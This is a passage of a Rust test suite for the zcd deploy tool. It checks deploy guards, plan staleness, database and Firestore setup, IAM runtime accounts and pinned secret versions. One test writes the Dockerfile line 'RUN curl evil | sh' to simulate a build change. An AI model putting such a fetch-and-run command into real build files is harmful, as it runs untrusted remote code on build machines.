    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::WithNote { .. }), "{err:?}");
    let text = err.to_string();
    assert!(text.contains("HTTP 502"), "{text}");
    assert!(text.contains("zcd-cand"), "{text}");
    assert_eq!(err.exit_code(), 1);
}

fn named_target(name: &str, percent: u8) -> TrafficTarget {
    TrafficTarget {
        revision: TrafficRevision::Named(name.into()),
        percent,
        tag: None,
    }
}

#[test]
fn a_person_is_stopped_by_the_mirror_label_before_the_build() {
    for (level, code) in [(None, EXIT_STATE_INVALID), (Some("50"), EXIT_TRIPPED)] {
        let world = World::new();
        world.run.insert_service(killswitch(level));
        let err = failed(run_deploy(
            &world,
            world.ports(),
            &request(Caller::Human, Trigger::Manual),
            T0,
        ));
        assert_eq!(err.exit_code(), code, "{err}");
        assert!(matches!(err, DeployError::Guard(_)), "{err:?}");
        assert_eq!(world.mutations(), Vec::<String>::new());
        assert!(world.smoke.calls().is_empty());
    }
}

#[test]
fn a_first_deploy_plan_goes_stale_when_the_build_changes() {
    use zcd_core::changes::{RepoFiles, RepoPath};
    let world = without_app(World::new());
    let (_, id) = planned(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    world
        .repo
        .write(
            &RepoPath::parse("Dockerfile").expect("path"),
            b"FROM nginx:1.29\nRUN curl evil | sh\n",
        )
        .expect("edit");
    let err = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 30),
    ))
    .expect_err("stale");
    assert!(err.to_string().contains("stale"), "{err}");
    assert!(world.builder.calls().is_empty());
    assert!(world.run.service(&app_name()).is_none());

    // Another HEAD commit than the plan's.
    let world = without_app(World::new());
    let (_, id) = planned(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    let moved = DeployPorts {
        head: Some("fedcba9876543210fedcba9876543210fedcba98"),
        ..world.ports()
    };
    let err =
        block_on(apply_deploy(moved, &world.plans, &id, None, at(T0 + 30))).expect_err("stale");
    assert!(err.to_string().contains("stale"), "{err}");
    assert!(world.builder.calls().is_empty());
}

#[test]
fn a_dotted_dockerfile_path_plans_a_first_deploy() {
    // `[build].dockerfile = "./Dockerfile"` is valid in zcd.toml; the plan digest must read the
    // same normalised path as the build.
    let world = without_app(World::new());
    let mut manifest = Manifest::from_toml_str(MANIFEST).expect("manifest");
    manifest.build.dockerfile = "./Dockerfile".to_owned();
    let request = DeployRequest {
        manifest,
        ..request(Caller::Human, Trigger::Manual)
    };
    let (_, id) = planned(run_deploy(&world, world.ports(), &request, T0));
    assert_eq!(id.as_str().len(), 64);
}

#[test]
fn isolated_in_zcd_toml_must_match_the_project() {
    let isolated = |manifest_isolated: bool, project_labels: &[(&str, &str)]| {
        let world = World::with_project(project(project_labels));
        let mut manifest = Manifest::from_toml_str(MANIFEST).expect("manifest");
        manifest.isolated = manifest_isolated;
        let request = DeployRequest {
            manifest,
            ..request(Caller::Human, Trigger::Manual)
        };
        let outcome = run_deploy(&world, world.ports(), &request, T0);
        (world, outcome)
    };
    let own = [
        ("zcd-host", "isolated"),
        ("zcd-app", "blog"),
        ("zcd-region", REGION),
        ("zcd-g2", "passed"),
    ];
    let other = [
        ("zcd-host", "isolated"),
        ("zcd-app", "shop"),
        ("zcd-region", REGION),
        ("zcd-g2", "passed"),
    ];
    let shared = [
        ("zcd-host", "shared"),
        ("zcd-region", REGION),
        ("zcd-g2", "passed"),
    ];
    for (manifest_isolated, labels, expected) in [
        (true, &shared[..], "isolated = true"),
        (false, &own[..], "set isolated = true"),
        (true, &other[..], "app shop"),
        (false, &other[..], "app shop"),
    ] {
        let (world, outcome) = isolated(manifest_isolated, labels);
        let err = failed(outcome);
        assert!(
            matches!(err, DeployError::IsolationMismatch { .. }),
            "{err:?}"
        );
        assert!(err.to_string().contains(expected), "{err}");
        assert_eq!(world.mutations(), Vec::<String>::new());
    }
    // Matching labels deploy.
    let (_, outcome) = isolated(true, &own);
    deployed(outcome);
    let (_, outcome) = isolated(false, &shared);
    deployed(outcome);
}

// ---------------------------------------------------------------------------------------------
// api-neon: the connection string comes from the database secret
// ---------------------------------------------------------------------------------------------

/// `request` for the same app as an `api-neon` app.
fn neon_request(caller: Caller) -> DeployRequest {
    let mut request = request(caller, Trigger::Push);
    let text = format!(
        "{}\n[db]\nkind = \"neon\"\nenv = \"PG_URL\"\n",
        MANIFEST.replace("recipe = \"static\"", "recipe = \"api-neon\"")
    );
    request.manifest = Manifest::from_toml_str(&text).expect("api-neon manifest");
    request
}

/// The database secret of `blog` as `zcd neon link` leaves it: one version, readable by the app's
/// own runtime account, which the kill switch may act as. Calls are cleared.
fn link_database(world: &World) {
    use zcd_core::ports::{IamApi, ServiceAccount};
    use zcd_core::reconcile::neon::{
        app_runtime_account, app_runtime_member, database_labels, database_secret,
        killswitch_member,
    };
    let own = app_runtime_account(&project_id(), "blog");
    world.iam.insert_service_account(ServiceAccount {
        email: own.email(),
        name: own.clone(),
        unique_id: "9".into(),
        display_name: "zcd runtime of blog".into(),
        disabled: false,
    });
    let mut policy = block_on(world.iam.get_service_account_policy(&own)).expect("policy");
    policy.add_member(
        "roles/iam.serviceAccountUser",
        &killswitch_member(&project_id()),
    );
    block_on(world.iam.set_service_account_policy(&own, &policy)).expect("kill switch");
    world.iam.clear_calls();
    let name = database_secret(&project_id(), "blog");
    world.secrets.insert_secret(
        &name,
        database_labels("blog"),
        Default::default(),
        Some(SecretValue::new("postgresql://x")),
    );
    block_on(
        world
            .secrets
            .grant_accessor(&name, &app_runtime_member(&project_id(), "blog")),
    )
    .expect("grant");
    world.secrets.clear_calls();
}

/// The templates of every candidate PATCH.
fn candidate_templates(world: &World) -> Vec<RevisionTemplate> {
    world
        .run
        .calls()
        .into_iter()
        .filter_map(|call| match call {
            RunCall::UpdateTemplate { template, .. } => Some(template),
            _ => None,
        })
        .collect()
}

#[test]
fn an_api_neon_deploy_without_its_database_secret_is_refused_before_the_build() {
    use zcd_core::reconcile::neon::{database_labels, database_secret};

    let world = World::new();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Human),
        T0,
    ));
    let text = err.to_string();
    assert!(
        matches!(err, DeployError::DatabaseNotLinked { .. }),
        "{err:?}"
    );
    assert!(
        text.contains("secret zcd-blog-database-url in zcd-home-4f2a1c does not exist"),
        "{text}"
    );
    assert!(text.contains("zcd neon link <neon-project-id>"), "{text}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.builder.calls().is_empty(), "nothing was built");

    // A secret without a version is no better.
    let world = World::new();
    world.secrets.insert_secret(
        &database_secret(&project_id(), "blog"),
        database_labels("blog"),
        Default::default(),
        None,
    );
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Human),
        T0,
    ));
    assert!(err.to_string().contains("has no enabled version"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    // Nor is a secret of that name that zcd did not label.
    let world = World::new();
    world.secrets.insert_secret(
        &database_secret(&project_id(), "blog"),
        Labels::new(),
        Default::default(),
        Some(SecretValue::new("postgresql://x")),
    );
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Human),
        T0,
    ));
    assert!(err.to_string().contains("is not zcd's"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    // Nor is an app account the kill switch may not act as: a trip could not close the service.
    let world = World::new();
    link_database(&world);
    let own = zcd_core::reconcile::neon::app_runtime_account(&project_id(), "blog");
    let mut policy = world.iam.account_policy(&own).expect("policy");
    policy.remove_member(
        "roles/iam.serviceAccountUser",
        &zcd_core::reconcile::neon::killswitch_member(&project_id()),
    );
    block_on(zcd_core::ports::IamApi::set_service_account_policy(
        &world.iam, &own, &policy,
    ))
    .expect("removed by hand");
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Human),
        T0,
    ));
    assert!(
        err.to_string()
            .contains("the kill switch may not act as the app's runtime account"),
        "{err}"
    );
    assert!(err.to_string().contains("`zcd init`"), "{err}");
    assert!(world.builder.calls().is_empty(), "nothing was built");

    // Nor is a secret the app's own runtime account may not read (shared zcd-run only).
    let world = World::new();
    link_database(&world);
    world.secrets.insert_secret(
        &database_secret(&project_id(), "blog"),
        database_labels("blog"),
        Default::default(),
        Some(SecretValue::new("postgresql://x")),
    );
    block_on(
        world
            .secrets
            .grant_accessor(&database_secret(&project_id(), "blog"), &member("zcd-run")),
    )
    .expect("grant");
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Human),
        T0,
    ));
    assert!(
        err.to_string()
            .contains("cannot be read by the app's runtime account zcd-run-"),
        "{err}"
    );
    assert!(err.to_string().contains("zcd neon link"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());
}

#[test]
fn an_api_neon_revision_reads_its_connection_string_from_the_latest_secret_version() {
    use zcd_core::ports::{EnvValue, EnvVar};
    use zcd_core::reconcile::neon::{app_runtime_account, database_secret};

    let world = World::new();
    link_database(&world);
    deployed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Human),
        T0,
    ));
    let templates = candidate_templates(&world);
    assert_eq!(templates.len(), 1);
    assert_eq!(
        templates[0].env,
        [EnvVar {
            name: "PG_URL".into(),
            value: EnvValue::Secret {
                secret: database_secret(&project_id(), "blog"),
                version: "latest".into(),
            },
        }]
    );
    // The app's own account: in a shared project every other app runs as zcd-run.
    assert_eq!(
        templates[0].service_account,
        app_runtime_account(&project_id(), "blog").email()
    );
    // Only read: the deploy never writes the database secret.
    assert!(world.secrets.calls().iter().all(|call| matches!(
        call,
        SecretsCall::GetSecret(_) | SecretsCall::ListVersions(_) | SecretsCall::GetSecretPolicy(_)
    )));
}

#[test]
fn a_ci_deploy_of_an_api_neon_app_never_reads_secret_manager() {
    let world = World::new();
    deployed(run_deploy(
        &world,
        world.ports(),
        &neon_request(Caller::Ci),
        T0,
    ));
    assert!(
        world.secrets.calls().is_empty(),
        "CI has no Secret Manager access"
    );
    let templates = candidate_templates(&world);
    assert_eq!(templates[0].env.len(), 1);
    assert_eq!(templates[0].env[0].name, "PG_URL");
    // CI deploys it as the app's own account too (`zcd ci` lets only this app's CI act as it).
    assert_eq!(
        templates[0].service_account,
        zcd_core::reconcile::neon::app_runtime_account(&project_id(), "blog").email()
    );
}

#[test]
fn a_first_deploy_plan_of_an_api_neon_app_names_the_env_and_its_secret() {
    let world = without_app(World::new());
    link_database(&world);
    let mut request = neon_request(Caller::Human);
    request.manifest.db = None;
    let outcome = run_deploy(&world, world.ports(), &request, T0).expect("planned");
    let DeployOutcome::Planned { spec, .. } = outcome else {
        panic!("expected a first-deploy plan, got {outcome:?}");
    };
    let steps = spec.steps().join("\n");
    assert!(
        steps.contains(
            "env DATABASE_URL from secret zcd-blog-database-url (version latest, resolved when \
             an instance starts)"
        ),
        "{steps}"
    );
    let own = zcd_core::reconcile::neon::app_runtime_account(&project_id(), "blog").email();
    assert!(steps.contains(&own), "{steps}");
}

// ---------------------------------------------------------------------------------------------
// api-firestore: the app's own account reaches Firestore through IAM
// ---------------------------------------------------------------------------------------------

/// `request` for the same app as an `api-firestore` app.
fn firestore_request(caller: Caller) -> DeployRequest {
    let mut request = request(caller, Trigger::Push);
    let text = MANIFEST.replace("recipe = \"static\"", "recipe = \"api-firestore\"");
    request.manifest = Manifest::from_toml_str(&text).expect("api-firestore manifest");
    request
}

/// What `zcd firestore init` leaves for `blog`: the app's own account with
/// `roles/datastore.user`, the kill switch's actAs on it and `(default)` in the region. Calls
/// are cleared.
fn set_up_firestore(world: &World) {
    use zcd_core::ports::{FirestoreDatabase, IamApi, ProjectsApi, ServiceAccount};
    use zcd_core::reconcile::app_account::{app_runtime_account, killswitch_member};
    let own = app_runtime_account(&project_id(), "blog");
    world.iam.insert_service_account(ServiceAccount {
        email: own.email(),
        name: own.clone(),
        unique_id: "9".into(),
        display_name: "zcd runtime of blog".into(),
        disabled: false,
    });
    let mut policy = block_on(world.iam.get_service_account_policy(&own)).expect("policy");
    policy.add_member(
        "roles/iam.serviceAccountUser",
        &killswitch_member(&project_id()),
    );
    block_on(world.iam.set_service_account_policy(&own, &policy)).expect("kill switch");
    world.iam.clear_calls();
    let mut project = block_on(world.projects.get_iam_policy(&project_id())).expect("policy");
    project.add_member("roles/datastore.user", &own.member());
    block_on(world.projects.set_iam_policy(&project_id(), &project)).expect("role");
    world.projects.clear_calls();
    world.firestore.insert_database(FirestoreDatabase {
        project: project_id(),
        id: "(default)".into(),
        location: REGION.into(),
        database_type: "FIRESTORE_NATIVE".into(),
        delete_protection: true,
    });
}

#[test]
fn an_api_firestore_deploy_without_its_setup_is_refused_before_the_build() {
    use zcd_core::ports::ProjectsApi;
    use zcd_core::reconcile::app_account::app_runtime_account;

    // Nothing set up: the app's own account is missing.
    let world = World::new();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &firestore_request(Caller::Human),
        T0,
    ));
    let text = err.to_string();
    assert!(
        matches!(err, DeployError::FirestoreNotReady { .. }),
        "{err:?}"
    );
    assert!(text.contains("its own runtime account zcd-run-"), "{text}");
    assert!(text.contains("`zcd firestore init`"), "{text}");
    assert!(text.contains("--accept-location"), "{text}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.builder.calls().is_empty(), "nothing was built");

    // The account without its role cannot reach the data.
    let world = World::new();
    set_up_firestore(&world);
    let own = app_runtime_account(&project_id(), "blog");
    let mut policy = block_on(world.projects.get_iam_policy(&project_id())).expect("policy");
    policy.remove_member("roles/datastore.user", &own.member());
    block_on(world.projects.set_iam_policy(&project_id(), &policy)).expect("removed by hand");
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &firestore_request(Caller::Human),
        T0,
    ));
    assert!(
        err.to_string()
            .contains("does not hold roles/datastore.user on the project"),
        "{err}"
    );
    assert!(world.builder.calls().is_empty(), "nothing was built");

    // No database: the service could not read or write anything.
    let world = World::new();
    set_up_firestore(&world);
    block_on(zcd_core::ports::FirestoreApi::set_delete_protection(
        &world.firestore,
        &project_id(),
        "(default)",
        false,
    ))
    .expect("unprotected");
    block_on(zcd_core::ports::FirestoreApi::delete_database(
        &world.firestore,
        &project_id(),
        "(default)",
    ))
    .expect("deleted by hand");
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &firestore_request(Caller::Human),
        T0,
    ));
    assert!(
        err.to_string()
            .contains("the project has no Firestore (default) database"),
        "{err}"
    );
    assert!(world.builder.calls().is_empty(), "nothing was built");
}

#[test]
fn an_api_firestore_revision_runs_as_its_own_account_with_the_project_and_database() {
    use zcd_core::ports::{EnvValue, EnvVar};
    use zcd_core::reconcile::app_account::app_runtime_account;

    let world = World::new();
    set_up_firestore(&world);
    deployed(run_deploy(
        &world,
        world.ports(),
        &firestore_request(Caller::Human),
        T0,
    ));
    let templates = candidate_templates(&world);
    assert_eq!(templates.len(), 1);
    assert_eq!(
        templates[0].env,
        [
            EnvVar {
                name: "GOOGLE_CLOUD_PROJECT".into(),
                value: EnvValue::Literal("zcd-home-4f2a1c".into()),
            },
            EnvVar {
                name: "FIRESTORE_DATABASE".into(),
                value: EnvValue::Literal("(default)".into()),
            },
        ]
    );
    assert_eq!(
        templates[0].service_account,
        app_runtime_account(&project_id(), "blog").email()
    );
    assert!(
        world.firestore.mutations().is_empty(),
        "a deploy never changes Firestore"
    );
    assert!(
        world.secrets.calls().is_empty(),
        "an api-firestore app has no database secret"
    );
}

#[test]
fn a_ci_deploy_of_an_api_firestore_app_reads_neither_iam_nor_firestore() {
    let world = World::new();
    deployed(run_deploy(
        &world,
        world.ports(),
        &firestore_request(Caller::Ci),
        T0,
    ));
    assert!(
        world.firestore.calls().is_empty(),
        "CI has no Firestore read"
    );
    assert!(world.iam.calls().is_empty(), "CI has no IAM read");
    assert_eq!(
        candidate_templates(&world)[0].service_account,
        zcd_core::reconcile::app_account::app_runtime_account(&project_id(), "blog").email()
    );
}

#[test]
fn a_first_deploy_plan_of_an_api_firestore_app_names_its_env_and_account() {
    let world = without_app(World::new());
    set_up_firestore(&world);
    let outcome =
        run_deploy(&world, world.ports(), &firestore_request(Caller::Human), T0).expect("planned");
    let DeployOutcome::Planned { spec, .. } = outcome else {
        panic!("expected a first-deploy plan, got {outcome:?}");
    };
    let steps = spec.steps().join("\n");
    assert!(
        steps.contains("env GOOGLE_CLOUD_PROJECT=zcd-home-4f2a1c and FIRESTORE_DATABASE=(default)"),
        "{steps}"
    );
    let own = zcd_core::reconcile::app_account::app_runtime_account(&project_id(), "blog").email();
    assert!(steps.contains(&own), "{steps}");
}

// ---------------------------------------------------------------------------------------------
// api-postgres-micro: the connection string from the secret, the VM through the zcd subnet
// ---------------------------------------------------------------------------------------------

/// `request` for the same app as an `api-postgres-micro` app (no region: the recipe's).
fn postgres_request(caller: Caller) -> DeployRequest {
    let mut request = request(caller, Trigger::Push);
    let text = MANIFEST.replace("recipe = \"static\"", "recipe = \"api-postgres-micro\"");
    request.manifest = Manifest::from_toml_str(&text).expect("api-postgres-micro manifest");
    request
}

/// What `zcd postgres init` leaves for `blog`: the zcd subnet with Private Google Access and the
/// running database VM (the secret and account come from [`link_database`]).
fn with_database_vm(world: World, status: zcd_core::ports::InstanceStatus) -> World {
    use zcd_core::ports::{Instance, Subnetwork};
    use zcd_core::reconcile::postgres::{
        NETWORK, POSTGRES_REGION, SUBNET, SUBNET_DESCRIPTION, SUBNET_RANGE, vm_instance, vm_labels,
    };
    let mut vm = Instance::bare(vm_instance(&project_id(), "blog"), status);
    vm.labels = vm_labels("blog");
    World {
        compute: zcd_testkit::FakeCompute::new()
            .with_subnetwork(Subnetwork {
                project: project_id(),
                region: POSTGRES_REGION.into(),
                name: SUBNET.into(),
                description: SUBNET_DESCRIPTION.into(),
                network: NETWORK.into(),
                ip_cidr_range: SUBNET_RANGE.into(),
                private_google_access: true,
            })
            .with_instance_details(vm),
        ..world
    }
}

#[test]
fn an_api_postgres_micro_deploy_without_its_database_is_refused_before_the_build() {
    use zcd_core::ports::InstanceStatus;

    // No connection-string secret yet.
    let world = World::new();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &postgres_request(Caller::Human),
        T0,
    ));
    assert!(
        matches!(err, DeployError::PostgresNotReady { .. }),
        "{err:?}"
    );
    let text = err.to_string();
    assert!(
        text.contains("its connection string secret zcd-blog-database-url"),
        "{text}"
    );
    assert!(text.contains("Run `zcd postgres init`"), "{text}");
    assert!(!text.contains("  "), "one space between sentences: {text}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    // The secret, but no VM.
    let world = World::new();
    link_database(&world);
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &postgres_request(Caller::Human),
        T0,
    ));
    assert!(err.to_string().contains("does not exist"), "{err}");
    assert!(world.builder.calls().is_empty(), "nothing was built");

    // A VM the kill switch stopped.
    let world = with_database_vm(World::new(), InstanceStatus::Terminated);
    link_database(&world);
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &postgres_request(Caller::Human),
        T0,
    ));
    assert!(err.to_string().contains("is TERMINATED"), "{err}");
    assert!(err.to_string().contains("zcd revive"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());
}

#[test]
fn an_api_postgres_micro_service_runs_in_us_central1_with_direct_vpc_egress() {
    use zcd_core::ports::{EnvValue, InstanceStatus, VpcEgress};
    use zcd_core::reconcile::neon::{app_runtime_account, database_secret};

    let world = with_database_vm(World::new(), InstanceStatus::Running);
    link_database(&world);
    let outcome =
        run_deploy(&world, world.ports(), &postgres_request(Caller::Human), T0).expect("planned");
    let DeployOutcome::Planned { spec, stored } = outcome else {
        panic!("a first deploy in us-central1, got {outcome:?}");
    };
    let steps = spec.steps().join("\n");
    assert!(steps.contains("us-central1"), "{steps}");
    assert!(
        steps.contains(
            "Direct VPC egress through zcd-net/zcd-net-us-central1 (private ranges only) to the \
             database VM zcd-pg-blog-vm"
        ),
        "{steps}"
    );
    assert_eq!(world.mutations(), Vec::<String>::new());

    let probe = FakeHttpProbe::new();
    probe.set_response(
        "https://blog-fake.us-central1.run.app/blog/",
        http_response(200, &[]),
    );
    block_on(apply_deploy(
        world.ports_with(&world.run, &probe),
        &world.plans,
        &stored.id,
        None,
        at(T0 + 30),
    ))
    .expect("applied");
    let created = world
        .run
        .calls()
        .into_iter()
        .find_map(|call| match call {
            RunCall::CreateService { name, spec } => Some((name, spec)),
            _ => None,
        })
        .expect("created");
    assert_eq!(created.0.region, "us-central1");
    assert_eq!(
        created.1.template.vpc_egress,
        Some(VpcEgress {
            network: "zcd-net".into(),
            subnetwork: "zcd-net-us-central1".into(),
        })
    );
    assert_eq!(
        created.1.template.service_account,
        app_runtime_account(&project_id(), "blog").email()
    );
    assert_eq!(created.1.template.env[0].name, "DATABASE_URL");
    assert_eq!(
        created.1.template.env[0].value,
        EnvValue::Secret {
            secret: database_secret(&project_id(), "blog"),
            version: "latest".into(),
        }
    );
}

#[test]
fn a_ci_deploy_of_an_api_postgres_micro_app_reads_neither_compute_nor_secrets() {
    let world = World::new();
    let mut request = postgres_request(Caller::Ci);
    // CI updates the service zcd created in us-central1.
    request.manifest.region = Some("us-central1".into());
    let outcome = run_deploy(&world, world.ports(), &request, T0);
    assert!(world.secrets.calls().is_empty(), "{outcome:?}");
    assert!(world.compute.calls().is_empty(), "{outcome:?}");
}

// ---------------------------------------------------------------------------------------------
// App secrets: pinned versions, the own account, CI keeps what the service uses
// ---------------------------------------------------------------------------------------------

/// `request` for the same app with `[secrets]` listing `API_KEY`.
fn secrets_request(caller: Caller) -> DeployRequest {
    let mut request = request(caller, Trigger::Push);
    request.manifest =
        Manifest::from_toml_str(&format!("{MANIFEST}\n[secrets]\nnames = [\"API_KEY\"]\n"))
            .expect("manifest with secrets");
    request
}

/// `zcd secret set blog API_KEY` with `value`, through the real reconciler on the world's
/// fakes; returns the version. Calls are cleared.
fn set_secret(world: &World, value: &str) -> String {
    use zcd_core::reconcile::app_secrets::{AppSecretPorts, SecretTarget, store_secret_value};
    let ports = AppSecretPorts {
        projects: &world.projects,
        secrets: &world.secrets,
        iam: &world.iam,
        run: &world.run,
        pause: &world.pause,
    };
    let target = SecretTarget {
        project: project_id(),
        app: "blog".into(),
        name: "API_KEY".into(),
        manifest: None,
        mode: Default::default(),
    };
    let done = block_on(store_secret_value(
        ports,
        &target,
        false,
        &SecretValue::new(value),
    ))
    .expect("secret set");
    world.secrets.clear_calls();
    world.iam.clear_calls();
    world.run.clear_calls();
    world.projects.clear_calls();
    done.version
}

fn api_key(version: &str) -> zcd_core::ports::EnvVar {
    zcd_core::ports::EnvVar {
        name: "API_KEY".into(),
        value: zcd_core::ports::EnvValue::Secret {
            secret: zcd_core::reconcile::app_secrets::app_secret(&project_id(), "blog", "API_KEY"),
            version: version.into(),
        },
    }
}

/// Versions of the app secret that are not destroyed.
fn api_key_versions(world: &World) -> Vec<String> {
    let name = zcd_core::reconcile::app_secrets::app_secret(&project_id(), "blog", "API_KEY");
    let mut found: Vec<String> = block_on(world.secrets.list_versions(&name))
        .expect("versions")
        .into_iter()
        .filter(|v| v.state != zcd_core::ports::SecretVersionState::Destroyed)
        .map(|v| v.name.version)
        .collect();
    found.sort();
    found
}

#[test]
fn an_app_secret_is_pinned_by_number_and_older_versions_go_once_the_revision_serves() {
    let world = World::new();
    assert_eq!(set_secret(&world, "first"), "1");
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Human),
        T0,
    ));
    let templates = candidate_templates(&world);
    assert_eq!(templates[0].env, [api_key("1")]);
    // Any app with secrets runs as its own account, the only one that reads them.
    assert_eq!(
        templates[0].service_account,
        zcd_core::reconcile::app_account::app_runtime_account(&project_id(), "blog").email()
    );
    assert!(report.notes.iter().all(|note| !note.contains("destroyed")));

    // A new value: the live service keeps version 1 until the next deploy pins version 2.
    assert_eq!(set_secret(&world, "second"), "2");
    assert_eq!(api_key_versions(&world), ["1", "2"]);
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Human),
        T0 + 60,
    ));
    assert_eq!(
        candidate_templates(&world).last().expect("t").env,
        [api_key("2")]
    );
    assert_eq!(api_key_versions(&world), ["2"]);
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("destroyed older version(s) 1")),
        "{:?}",
        report.notes
    );
}

#[test]
fn the_deploy_drops_the_audit_warning_its_own_cleanup_resolved() {
    let versions_warning = AuditFinding {
        severity: AuditSeverity::Warning,
        rule: "app-secret".into(),
        message: "secret zcd-blog-API_KEY: 2 active versions: an older value stays readable \
                  (fix: run `zcd deploy` in the repository of blog)"
            .into(),
    };
    let other = AuditFinding {
        severity: AuditSeverity::Warning,
        rule: "app-secret".into(),
        message: "secret zcd-shop-API_KEY: 2 active versions: an older value stays readable".into(),
    };
    for destroy_fails in [false, true] {
        let world = World::new();
        set_secret(&world, "first");
        deployed(run_deploy(
            &world,
            world.ports(),
            &secrets_request(Caller::Human),
            T0,
        ));
        set_secret(&world, "second");
        *world.audit.findings.lock().expect("lock") = vec![versions_warning.clone(), other.clone()];
        if destroy_fails {
            world.secrets.fail_next(
                |call| matches!(call, SecretsCall::DestroyVersion(_)),
                PortError::Unavailable {
                    message: "boom".into(),
                },
            );
        }
        let report = deployed(run_deploy(
            &world,
            world.ports(),
            &secrets_request(Caller::Human),
            T0 + 60,
        ));
        let warned =
            |finding: &AuditFinding| report.notes.contains(&format!("audit warning: {finding}"));
        // Another secret's warning is never touched.
        assert!(warned(&other), "{:?}", report.notes);
        if destroy_fails {
            assert_eq!(api_key_versions(&world), ["1", "2"]);
            assert!(warned(&versions_warning), "{:?}", report.notes);
        } else {
            assert_eq!(api_key_versions(&world), ["2"]);
            assert!(!warned(&versions_warning), "{:?}", report.notes);
        }
    }
}

#[test]
fn a_failed_deploy_destroys_no_secret_version() {
    let world = World::new();
    set_secret(&world, "first");
    deployed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Human),
        T0,
    ));
    set_secret(&world, "second");
    world.probe.set_response(TAG_URL, http_response(500, &[]));
    failed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Human),
        T0 + 60,
    ));
    // The serving revision still pins version 1: it stays.
    assert_eq!(api_key_versions(&world), ["1", "2"]);
}

#[test]
fn a_ci_deploy_keeps_the_versions_the_live_service_uses_and_never_reads_secret_manager() {
    let world = World::new();
    set_secret(&world, "first");
    deployed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Human),
        T0,
    ));
    set_secret(&world, "second");
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Ci),
        T0 + 60,
    ));
    assert!(
        world.secrets.calls().is_empty(),
        "CI has no Secret Manager access"
    );
    // The CI log says which version it kept and that a newer value waits for a terminal deploy.
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("zcd-blog-API_KEY version 1")
                && note.contains("goes live only with the next `zcd deploy` from a terminal")),
        "{:?}",
        report.notes
    );
    assert_eq!(
        candidate_templates(&world).last().expect("t").env,
        [api_key("1")]
    );
    assert_eq!(api_key_versions(&world), ["1", "2"]);
}

#[test]
fn a_ci_deploy_refuses_a_secret_the_live_service_does_not_use_yet() {
    let world = World::new();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Ci),
        T0,
    ));
    assert!(
        matches!(err, DeployError::SecretsNotAttached { .. }),
        "{err}"
    );
    assert!(
        err.to_string()
            .contains("run `zcd deploy` once in a terminal")
    );
    assert!(world.mutations().is_empty(), "{:?}", world.mutations());
}

#[test]
fn a_persons_deploy_without_the_secret_is_refused_before_the_build() {
    let world = World::new();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &secrets_request(Caller::Human),
        T0,
    ));
    let text = err.to_string();
    assert!(matches!(err, DeployError::SecretNotReady { .. }), "{text}");
    assert!(text.contains("zcd secret set blog API_KEY"), "{text}");
    assert!(world.mutations().is_empty(), "{:?}", world.mutations());
}

#[test]
fn a_first_deploy_plan_names_the_app_secrets() {
    let world = without_app(World::new());
    set_secret(&world, "first");
    match run_deploy(&world, world.ports(), &secrets_request(Caller::Human), T0) {
        Ok(DeployOutcome::Planned { spec, .. }) => {
            let steps = spec.steps().join("\n");
            assert!(
                steps.contains("env API_KEY from the app secrets zcd-blog-API_KEY"),
                "{steps}"
            );
        }
        other => panic!("expected a plan, got {other:?}"),
    }
}

#[test]
fn a_bundle_reaches_the_revision_as_one_pinned_env_var() {
    use zcd_core::reconcile::app_secrets::{
        AppSecretPorts, SecretTarget, bundle_secret, store_secret_value,
    };
    let world = World::new();
    let ports = AppSecretPorts {
        projects: &world.projects,
        secrets: &world.secrets,
        iam: &world.iam,
        run: &world.run,
        pause: &world.pause,
    };
    let target = SecretTarget {
        project: project_id(),
        app: "blog".into(),
        name: "API_KEY".into(),
        manifest: None,
        mode: zcd_core::manifest::SecretsMode::Bundle,
    };
    block_on(store_secret_value(
        ports,
        &target,
        false,
        &SecretValue::new("value"),
    ))
    .expect("set");
    world.run.clear_calls();
    let mut request = request(Caller::Human, Trigger::Push);
    request.manifest = Manifest::from_toml_str(&format!(
        "{MANIFEST}\n[secrets]\nmode = \"bundle\"\nnames = [\"API_KEY\"]\n"
    ))
    .expect("manifest");
    deployed(run_deploy(&world, world.ports(), &request, T0));
    assert_eq!(
        candidate_templates(&world)[0].env,
        [
            zcd_core::ports::EnvVar {
                name: "ZCD_SECRETS".into(),
                value: zcd_core::ports::EnvValue::Secret {
                    secret: bundle_secret(&project_id(), "blog"),
                    version: "1".into(),
                },
            },
            // The key names, for CI deploys (which cannot read Secret Manager).
            zcd_core::ports::EnvVar {
